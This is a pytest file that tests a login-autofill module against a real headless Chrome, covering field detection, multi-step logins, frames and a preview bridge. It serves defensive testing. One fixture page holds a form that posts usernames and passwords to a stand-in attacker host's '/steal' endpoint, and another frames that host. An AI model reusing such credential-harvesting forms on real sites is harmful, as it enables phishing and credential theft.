"""Login filling against a real Chrome: field detection, events, frames, submit.

Chrome serves https pages of two hosts (``login.test`` and ``evil.test``,
both mapped to a local TLS server) and is driven through the same DevTools
client the backend uses, over a loopback stream standing in for
``open_tcp``.
"""

from __future__ import annotations

import asyncio
import datetime
import ipaddress
import shutil
import ssl
import tempfile
import threading
import time
from collections.abc import AsyncIterator, Iterator
from dataclasses import dataclass
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

import pytest
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.x509.oid import NameOID
from typing_extensions import override

from apps.harness.access.base import WorkspaceByteStream
from apps.harness.browser import login
from apps.harness.browser.cdp import CdpConnection, CdpObject
from apps.previews.realtime import ingress
from tests.apps.harness.support.fakes import FakeAccessor

_CANDIDATES = ("/opt/google/chrome/google-chrome", "google-chrome", "chromium")
CHROME = next((path for name in _CANDIDATES if (path := shutil.which(name))), None)

# A controlled input the way React tracks it: an own `value` property records
# what scripts set, and `input` events only count values that differ from it.
_TRACKED = """
<script>
const state = {};
for (const el of document.querySelectorAll('input')) {
  const native = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
  let tracked = '';
  Object.defineProperty(el, 'value', {
    get() { return native.get.call(this); },
    set(v) { tracked = v; native.set.call(this, v); },
  });
  el.addEventListener('input', () => {
    if (el.value !== tracked) { tracked = el.value; state[el.name] = el.value; }
  });
  el.addEventListener('change', () => { state[el.name + ':changed'] = true; });
  el.addEventListener('keydown', (event) => {
    if (event.key === 'Enter') document.title = 'enter:' + JSON.stringify(state);
  });
}
window.loginState = state;
</script>
"""

PAGES = {
    "/react": f"""
        <input name="email" type="email" autocomplete="username">
        <input name="pw" type="password">
        <input name="hidden-pw" type="password" style="display:none">
        <button>Sign in</button>{_TRACKED}""",
    "/form": """
        <form action="/done" method="post">
          <input name="search" type="text" placeholder="Search">
          <input name="login" type="text">
          <input name="pw" type="password" autocomplete="current-password">
          <input name="new" type="password" autocomplete="new-password">
          <button type="submit">Sign in</button>
        </form>""",
    "/email-step": f"""
        <input name="identifier" type="text" aria-label="Email or phone">{_TRACKED}""",
    "/totp": f"""
        <input name="otp" inputmode="numeric" autocomplete="one-time-code">{_TRACKED}""",
    "/foreign-action": """
        <form action="https://evil.test:{port}/steal" method="post">
          <input name="user" type="email"><input name="pw" type="password">
        </form>""",
    "/framed": """<p>Sign in below</p>
        <iframe src="https://evil.test:{port}/react" width="400" height="200"></iframe>""",
    "/empty": "<p>Nothing to fill</p>",
    # The web app framing a preview: it fills a test login through the bridge.
    "/preview": """
        <iframe src="/preview-app"></iframe>
        <script>
        addEventListener('message', (event) => {
          const app = document.querySelector('iframe').contentWindow;
          if (event.data.type === 'opencuria:preview-page' && !window.reportedPort) {
            window.reportedPort = event.data.port;
            app.postMessage({type: 'opencuria:preview-fill-login',
              username: 'admin@example.com', password: 'admin'}, location.origin);
          } else if (event.data.type === 'opencuria:preview-login-filled') {
            window.fills = (window.fills || 0) + 1;
            document.title = 'filled:' + event.data.filled.join(',');
          }
        });
        </script>""",
    # A preview page of workspace port 5173 with the served bridge script.
    "/preview-app": f"""
        <input name="email" type="email" autocomplete="username">
        <input name="pw" type="password">{_TRACKED}
        <script>window.postMessage({{type: 'opencuria:preview-fill-login',
          username: 'own', password: 'own'}}, '*');</script>
        <script data-port="5173">{
        ingress._BRIDGE.replace(
            ingress._ORIGIN_PLACEHOLDER, '"https://login.test:{port}"'
        )
    }</script>""",
}


@dataclass
class Site:
    """A local TLS server for ``login.test`` and ``evil.test``."""

    port: int

    def url(self, host: str, path: str) -> str:
        return f"https://{host}:{self.port}{path}"

    def origin(self, host: str) -> str:
        return f"https://{host}:{self.port}"


def _certificate(directory: Path) -> tuple[Path, Path]:
    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "login.test")])
    now = datetime.datetime.now(datetime.UTC)
    certificate = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(days=1))
        .not_valid_after(now + datetime.timedelta(days=1))
        .add_extension(
            x509.SubjectAlternativeName(
                [
                    x509.DNSName("login.test"),
                    x509.DNSName("evil.test"),
                    x509.IPAddress(ipaddress.ip_address("127.0.0.1")),
                ]
            ),
            critical=False,
        )
        .sign(key, hashes.SHA256())
    )
    cert_path, key_path = directory / "cert.pem", directory / "key.pem"
    cert_path.write_bytes(certificate.public_bytes(serialization.Encoding.PEM))
    key_path.write_bytes(
        key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    return cert_path, key_path


@pytest.fixture(scope="module")
def site() -> Iterator[Site]:
    port_holder: list[int] = []

    class Handler(BaseHTTPRequestHandler):
        def _send(self, body: str) -> None:
            data = f"<!doctype html><html><body>{body}</body></html>".encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def do_GET(self) -> None:
            self._send(PAGES.get(self.path, "").replace("{port}", str(port_holder[0])))

        def do_POST(self) -> None:
            length = int(self.headers.get("Content-Length") or 0)
            self.rfile.read(length)
            self._send("<p>posted</p>")

    with tempfile.TemporaryDirectory() as directory:
        cert, key = _certificate(Path(directory))
        server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(cert, key)
        server.socket = context.wrap_socket(server.socket, server_side=True)
        port_holder.append(server.server_address[1])
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        try:
            yield Site(port_holder[0])
        finally:
            server.shutdown()
            server.server_close()


class _Loopback(WorkspaceByteStream):
    """A TCP connection on this machine in the shape of a workspace stream."""

    def __init__(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
        super().__init__("ws", "loopback")
        self.reader, self.writer = reader, writer

    @override
    async def receive(self) -> bytes:
        return await self.reader.read(65536)

    @override
    async def send(self, data: bytes) -> None:
        self.writer.write(data)
        await self.writer.drain()

    @override
    async def send_eof(self) -> None:
        self.writer.write_eof()

    @override
    async def aclose(self) -> None:
        self.writer.close()

    @override
    async def wait_closed(self) -> int | None:
        return 0


class ChromeAccessor(FakeAccessor):
    """Tunnels ``open_tcp`` of the DevTools port to the local Chrome."""

    def __init__(self, port: int) -> None:
        super().__init__()
        self.port = port

    @override
    async def open_tcp(
        self,
        host: str,
        port: int,
        *,
        tls: bool = False,
        server_hostname: str | None = None,
        timeout: float | None = None,
    ) -> WorkspaceByteStream:
        return _Loopback(*await asyncio.open_connection("127.0.0.1", self.port))


@pytest.fixture
async def chrome_port(site: Site) -> AsyncIterator[int]:
    if CHROME is None:
        pytest.skip("Real browser test needs Google Chrome")
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as profile:
        process = await asyncio.create_subprocess_exec(
            CHROME,
            "--headless=new",
            "--no-sandbox",
            "--disable-gpu",
            f"--user-data-dir={profile}",
            "--remote-debugging-port=0",
            "--ignore-certificate-errors",
            "--host-resolver-rules=MAP login.test 127.0.0.1, MAP evil.test 127.0.0.1",
            "about:blank",
            stdout=asyncio.subprocess.DEVNULL,
            stderr=asyncio.subprocess.DEVNULL,
        )
        active = Path(profile) / "DevToolsActivePort"
        try:
            deadline = time.monotonic() + 30
            while not active.exists() or not active.read_text().strip():
                if process.returncode is not None or time.monotonic() > deadline:
                    pytest.fail("Chrome did not open DevTools")
                await asyncio.sleep(0.1)
            yield int(active.read_text().splitlines()[0])
        finally:
            if process.returncode is None:
                process.terminate()
                try:
                    await asyncio.wait_for(process.wait(), 10)
                except TimeoutError:
                    process.kill()
                    await process.wait()


@pytest.fixture
async def cdp(chrome_port: int) -> AsyncIterator[CdpConnection]:
    connection = await CdpConnection.open(ChromeAccessor(chrome_port))
    yield connection
    await connection.aclose()


async def _open(cdp: CdpConnection, url: str) -> login.LoginPage:
    """Show *url* in the only tab and return it as the active page."""
    targets = await cdp.call("Target.getTargets")
    for info in targets["targetInfos"]:
        if info["type"] == "page":
            await cdp.call("Target.closeTarget", {"targetId": info["targetId"]})
    created = await cdp.call("Target.createTarget", {"url": url})
    attached = await cdp.call(
        "Target.attachToTarget", {"targetId": created["targetId"], "flatten": True}
    )
    session = attached["sessionId"]
    for _ in range(100):
        state = await _evaluate(cdp, session, "document.readyState + location.href")
        if state == f"complete{url}":
            break
        await asyncio.sleep(0.05)
    page = await login.active_page(cdp)
    assert page is not None
    return page


async def _evaluate(cdp: CdpConnection, session: str, expression: str) -> Any:
    result: CdpObject = await cdp.call(
        "Runtime.evaluate",
        {"expression": expression, "returnByValue": True},
        session_id=session,
    )
    return result["result"].get("value")


async def test_fills_a_tracked_input_like_react_sees_typing_and_submits_with_enter(
    cdp: CdpConnection, site: Site
) -> None:
    page = await _open(cdp, site.url("login.test", "/react"))
    assert page.origin == site.origin("login.test")

    form = await login.find_login_form(cdp, page, {site.origin("login.test")})
    assert form is not None
    assert form.fields == ("username", "password")
    assert form.action_origin is None
    filled = await login.fill(
        cdp, page, form, {"username": "me@login.test", "password": "s3cret!"}
    )
    await login.submit(cdp, page, form)

    assert filled == ("username", "password")
    state = await _evaluate(cdp, page.session_id, "window.loginState")
    assert state == {
        "email": "me@login.test",
        "email:changed": True,
        "pw": "s3cret!",
        "pw:changed": True,
    }
    assert (await _evaluate(cdp, page.session_id, "document.title")).startswith(
        "enter:"
    )
    # The page's own world never sees the detector's element references.
    assert await _evaluate(cdp, page.session_id, "typeof window.__opencuriaLogin") == (
        "undefined"
    )


async def test_picks_the_login_fields_of_a_form_and_submits_it(
    cdp: CdpConnection, site: Site
) -> None:
    page = await _open(cdp, site.url("login.test", "/form"))
    form = await login.find_login_form(cdp, page, {site.origin("login.test")})
    assert form is not None
    assert form.action_origin == site.origin("login.test")

    await login.fill(cdp, page, form, {"username": "me", "password": "pw"})
    values = await _evaluate(
        cdp,
        page.session_id,
        "[...document.querySelectorAll('input')].map((el) => el.value)",
    )
    assert values == ["", "me", "pw", ""]
    await login.submit(cdp, page, form)
    for _ in range(100):
        if await _evaluate(cdp, page.session_id, "location.pathname") == "/done":
            break
        await asyncio.sleep(0.05)
    assert await _evaluate(cdp, page.session_id, "document.body.innerText") == "posted"


@pytest.mark.parametrize(
    ("path", "fields"),
    [("/email-step", ("username",)), ("/totp", ("totp",)), ("/empty", ())],
)
async def test_detects_each_step_of_a_multi_step_login(
    cdp: CdpConnection, site: Site, path: str, fields: tuple[str, ...]
) -> None:
    page = await _open(cdp, site.url("login.test", path))

    form = await login.find_login_form(cdp, page, {site.origin("login.test")})

    assert (form.fields if form else ()) == fields


async def test_reports_a_form_that_submits_to_another_origin(
    cdp: CdpConnection, site: Site
) -> None:
    page = await _open(cdp, site.url("login.test", "/foreign-action"))

    form = await login.find_login_form(cdp, page, {site.origin("login.test")})

    assert form is not None
    assert form.action_origin == site.origin("evil.test")


async def test_never_inspects_frames_or_pages_of_other_origins(
    cdp: CdpConnection, site: Site
) -> None:
    framed = await _open(cdp, site.url("login.test", "/framed"))

    assert await login.find_login_form(cdp, framed, {site.origin("login.test")}) is None
    assert site.origin("evil.test") in framed.frame_origins
    page = await _open(cdp, site.url("evil.test", "/react"))
    assert await login.find_login_form(cdp, page, {site.origin("login.test")}) is None


async def test_the_preview_bridge_fills_a_test_login_for_the_framing_web_app(
    cdp: CdpConnection, site: Site
) -> None:
    """The bridge fills with the same kit, only for the web app framing it."""
    page = await _open(cdp, site.url("login.test", "/preview"))

    title = ""
    for _ in range(100):
        title = await _evaluate(cdp, page.session_id, "document.title")
        if title:
            break
        await asyncio.sleep(0.05)

    assert title == "filled:username,password"
    assert await _evaluate(cdp, page.session_id, "window.reportedPort") == 5173
    await asyncio.sleep(0.2)
    # The page's own message (not the web app's) filled nothing.
    assert await _evaluate(cdp, page.session_id, "window.fills") == 1
    state = await _evaluate(cdp, page.session_id, "frames[0].loginState")
    assert state == {
        "email": "admin@example.com",
        "email:changed": True,
        "pw": "admin",
        "pw:changed": True,
    }
